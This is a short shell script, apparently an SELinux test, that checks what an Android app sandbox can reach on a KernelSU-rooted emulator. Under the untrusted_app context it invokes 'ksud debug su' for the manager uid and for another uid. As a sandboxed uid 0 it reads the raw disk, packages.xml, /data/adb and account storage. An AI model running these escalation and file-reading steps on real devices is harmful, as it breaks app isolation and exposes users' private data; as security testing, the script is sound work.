# Root (KernelSU) and what a broken app can reach; runs in Android's root shell. Test only (tools/qemu_selinux_test.py).
[ -f /data/local/tmp/as ] || { cp /data/local/tmp/as.bin /data/local/tmp/as; chmod 755 /data/local/tmp/as; }
B=/postinstall/busybox; H=/data/local/tmp/as
U=$(/system/bin/pm list packages -U me.weishu.kernelsu | sed 's/.*uid://;s/,.*//'); L=$(/system/bin/pm path me.weishu.kernelsu | sed 's/package://;s/base.apk//;q')
K=$(find $L -name 'libksud.so' | head -1); echo "$(/system/bin/getenforce) manager $U $K"
A=u:r:untrusted_app:s0:c1,c257,c512,c768
cat > /data/local/tmp/r.sh <<'X'
/system/bin/id; echo ok > /data/adb/t && cat /data/adb/t; mkdir -p /data/adb/modules && echo modules-ok; mount -t tmpfs none /data/adb/modules && umount /data/adb/modules && echo mount-ok; /system/bin/pm path android; /system/bin/setprop debug.t 1; /system/bin/getprop debug.t; ls /data/data | wc -l
X
echo "== sandbox check"; $H 10235 $A /system/bin/id 2>&1
[ -n "$K" ] || { cp /data/adb/ksud /data/local/tmp/kd; chmod 755 /data/local/tmp/kd; K=/data/local/tmp/kd; }
echo "== root for the manager app, from the app sandbox"; $H $U $A $K debug su < /data/local/tmp/r.sh 2>&1 | head -12
echo "== root for another app"; $H 10999 $A $K debug su < /data/local/tmp/r.sh 2>&1 | head -3
echo "== sandboxed app that got uid 0 through a bug"
T="$H 0 $A /system/bin/toybox"
echo "disk:"; $T head -c 8 /dev/block/nvme0n1 2>&1 | $B tr -cd ' -~' | head -c 90; echo; echo "packages.xml:"; $T cat /data/system/packages.xml 2>&1 | head -c 90 | $B tr -cd ' -~'; echo; echo "adb:"; $T ls /data/adb 2>&1 | head -2; echo "accounts:"; $T ls /data/system_ce/0 2>&1 | head -2; echo "dessert.cfg:"; $T head -1 /postinstall/dessert/dessert.cfg 2>&1; echo "write dessert:"; $T touch /postinstall/dessert/x 2>&1
